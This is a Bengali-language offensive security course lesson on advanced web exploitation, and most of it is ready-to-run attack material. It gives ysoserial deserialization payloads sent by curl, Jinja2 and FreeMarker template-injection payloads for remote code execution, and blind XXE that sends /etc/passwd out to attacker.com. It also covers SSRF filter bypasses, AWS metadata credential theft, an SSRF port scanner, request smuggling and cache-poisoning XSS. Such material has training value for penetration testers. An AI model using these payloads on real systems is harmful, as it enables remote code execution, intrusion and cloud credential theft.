# ক্লাস ১১: Advanced Web Exploitation — Deserialization, SSTI ও XXE 🕸️

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঞান:** HTTP, Web basics, Python/Java basics

---

## 🎯 এই ক্লাসে যা শিখবেন

- Java/PHP/Python Deserialization Exploitation
- Server-Side Template Injection (SSTI) — RCE
- XML External Entity (XXE) Injection
- HTTP Request Smuggling
- Server-Side Request Forgery (SSRF) Advanced

---

## ১. Java Deserialization — RCE

```
Deserialization == converting serialized bytes back to object
Vulnerability: untrusted data deserialize করলে code execute হতে পারে

শিকার: Jenkins, WebLogic, JBoss, Struts, Apache Commons
```

```java
// Vulnerable Java code:
ObjectInputStream ois = new ObjectInputStream(request.getInputStream());
Object obj = ois.readObject();  // ❌ untrusted input!

// কারণ: readObject() → class এর readObject() call করে
// Gadget chain: আমরা এমন class chain তৈরি করি যা execute করে
```

```bash
# ysoserial — Java deserialization payload generator
# github.com/frohoff/ysoserial

# Payload তৈরি করুন:
java -jar ysoserial.jar CommonsCollections6 "whoami" > payload.ser

# Send করুন:
curl -X POST https://target.com/vulnerable-endpoint \
  --data-binary @payload.ser \
  -H "Content-Type: application/x-java-serialized-object"

# Common gadget chains:
# CommonsCollections1-7, Spring1, ROME, Jdk7u21

# Burp Suite plugin: Java Deserialization Scanner
# Manual: Burp → Repeater → binary mode → paste serialized bytes
```

### PHP Object Injection

```php
<?php
// Vulnerable PHP:
class Config {
    public $db_pass;
    public $log_file;

    // Magic method — unserialize এর পর call হয়!
    public function __wakeup() {
        file_put_contents($this->log_file, "Login: " . date('Y-m-d'));
    }

    public function __destruct() {
        // object destroy হলে call হয়
        if ($this->db_pass == "secret") {
            system("id");  // ❌ RCE!
        }
    }
}

// Vulnerable endpoint:
$data = $_GET['data'];
$obj = unserialize($data);  // ❌
?>

// Exploit payload:
<?php
class Config {
    public $db_pass = "secret";
    public $log_file = "/tmp/pwned";
}
$payload = serialize(new Config());
echo base64_encode($payload);
// → output: data=base64_encoded_payload
?>
```

---

## ২. SSTI (Server-Side Template Injection) — RCE

```
Template Engine এ user input inject হলে code execute সম্ভব

Detected:
- Jinja2 (Python/Flask): {{7*7}} → 49
- Twig (PHP): {{7*7}} → 49
- FreeMarker (Java): ${7*7} → 49
- Velocity (Java): #set($x=7*7)${x}

Template Engine খুঁজুন এবং পরীক্ষা করুন:
${7*7}  ← FreeMarker, Jinja2
{{7*7}} ← Jinja2, Twig
<%= 7*7 %> ← ERB (Ruby)
#{7*7} ← Pebble (Java)
```

```python
# Jinja2 SSTI → RCE (Python/Flask)

# Step 1: Injection confirm করুন
# Input: {{7*7}} → Output: 49

# Step 2: Object hierarchy traverse করুন
{{''.__class__.__mro__[2].__subclasses__()}}
# এটি সব available subclass দেখাবে

# Step 3: subprocess.Popen খুঁজুন
{% for x in ''.__class__.__mro__[2].__subclasses__() %}
  {% if 'Popen' in x.__name__ %}
    {{ x(['id'], stdout=-1).communicate() }}
  {% endif %}
{% endfor %}

# Step 4: পরিষ্কার RCE payload
{{''.__class__.mro()[1].__subclasses__()[439]('id',shell=True,stdout=-1).communicate()}}
# (class index ভিন্ন হতে পারে)

# Automated: tplmap tool
# github.com/epinna/tplmap
python3 tplmap.py -u "https://target.com/page?name=*" --os-shell
```

```java
// FreeMarker SSTI (Java)
// Template injection:
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}

// FreeMarker RCE with class:
${product.class.forName("java.lang.Runtime").getMethod("exec","".class).invoke(
  product.class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),
  "id"
)}
```

---

## ৩. XXE (XML External Entity) Injection

```xml
<!-- Vulnerable XML parser — classic XXE -->
<!-- Attacker controlled XML: -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>
  <name>&xxe;</name>
</root>
<!-- → /etc/passwd contents লিখে দেবে! -->

<!-- SSRF via XXE: -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://internal-server/api/secret">
]>
<root>&xxe;</root>

<!-- Blind XXE — Out-of-Band (OOB): -->
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
  %dtd;
]>

<!-- evil.dtd on attacker.com: -->
<!ENTITY % all "<!ENTITY send SYSTEM 'http://attacker.com/?data=%file;'>">
%all;
<!-- এটি /etc/passwd আপনার server এ পাঠাবে! -->
```

```python
# Burp Suite দিয়ে XXE test:
# 1. XML request intercept করুন
# 2. DOCTYPE declaration যোগ করুন
# 3. Response দেখুন

# XXE payload generator:
def xxe_file_read(filepath, encoding="UTF-8"):
    return f"""<?xml version="1.0" encoding="{encoding}"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file://{filepath}">
]>
<root><data>&xxe;</data></root>"""

# XXE → SSRF → Cloud metadata:
xxe_aws = """<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<root>&xxe;</root>"""
```

---

## ৪. HTTP Request Smuggling

```
Smuggling: Front-end ও Back-end server এর Content-Length ও
Transfer-Encoding parsing incompatibility exploit করুন

Types:
├── CL.TE: Front-end uses Content-Length, Back-end uses Transfer-Encoding
├── TE.CL: Front-end uses TE, Back-end uses CL
└── TE.TE: Both use TE, but one can be obfuscated
```

```http
# CL.TE Smuggling Attack:
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED


# TE.CL Smuggling:
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked

12
SMUGGLED_REQUEST
0


# Impact:
# ├── Bypass security controls
# ├── Poison response cache
# ├── Capture other users' requests
# └── XSS/SSRF via smuggled payload

# Tools:
# Burp Extension: HTTP Request Smuggler
# smuggler.py (github.com/defparam/smuggler)
python3 smuggler.py -u https://target.com
```

---

## ৫. Advanced SSRF

```python
# SSRF = Server-Side Request Forgery
# Server আমাদের controlled URL fetch করে

# ─── Cloud Metadata Endpoints ──────────────────────────────
AWS:      http://169.254.169.254/latest/meta-data/
          http://169.254.169.254/latest/meta-data/iam/security-credentials/role-name
GCP:      http://metadata.google.internal/computeMetadata/v1/
Azure:    http://169.254.169.254/metadata/instance?api-version=2021-02-01
          (Header: Metadata: true)

# ─── Bypass Techniques ────────────────────────────────────
# Filter bypass (localhost block):
http://2130706433/         # decimal: 127.0.0.1
http://0177.0.0.1/         # octal: 127.0.0.1
http://0x7f.0x0.0x0.0x1/  # hex: 127.0.0.1
http://[::]                 # IPv6 loopback
http://spoofed.domain/     # DNS → 127.0.0.1

# Redirect chain:
# https://evil.com/redirect → 301/302 → http://localhost/admin

# ─── SSRF → AWS Credentials Theft ────────────────────────
# URL: http://169.254.169.254/latest/meta-data/iam/security-credentials/EC2Role
# Response:
{
  "AccessKeyId": "ASIA...",
  "SecretAccessKey": "...",
  "Token": "..."
}
# এই credentials দিয়ে AWS CLI ব্যবহার করুন!

# ─── SSRF → Internal Service Discovery ───────────────────
import requests, concurrent.futures

def check_ssrf_port(base_url, port):
    payload = f"http://localhost:{port}"
    try:
        r = requests.post(base_url, data={"url": payload}, timeout=3)
        return port, len(r.text), r.status_code
    except: return port, 0, 0

# Internal network scan via SSRF:
with concurrent.futures.ThreadPoolExecutor(max_workers=50) as ex:
    futures = [ex.submit(check_ssrf_port, "https://target.com/fetch", p)
               for p in range(1, 10000)]
    for f in concurrent.futures.as_completed(futures):
        port, size, status = f.result()
        if size > 0:
            print(f"Open port: {port} (size={size})")
```

---

## ৬. Web Cache Poisoning

```http
# Cache Poisoning: cache কে আমাদের malicious response store করাই

# Step 1: Unkeyed header খুঁজুন
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

# যদি response এ evil.com দেখায় আর cache হয় → Poisoning সম্ভব!

# Step 2: XSS payload inject করুন
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com"><script>alert(1)</script>
# যদি cache হয় → সব visitor এর কাছে এটি দেখাবে!

# Step 3: Cache buster দিয়ে isolate করুন
GET /?cb=1234 HTTP/1.1  # unique parameter
```

---

## ✅ চেকলিস্ট

- [ ] Java deserialization ysoserial দিয়ে exploit করেছি
- [ ] PHP object injection বুঝি ও exploit করেছি
- [ ] SSTI দিয়ে RCE করেছি (Jinja2)
- [ ] XXE File Read করেছি
- [ ] Blind XXE OOB data exfiltration বুঝি
- [ ] HTTP Request Smuggling বুঝি
- [ ] AWS metadata endpoint এ SSRF করেছি
- [ ] PortSwigger Academy Web Security Labs সম্পন্ন করেছি

---

[⬅️ Class 10: AV/EDR Evasion](class-10.md) | [🏠 হোম](README.md) | [➡️ Class 12: OAuth & JWT Attacks](class-12.md)
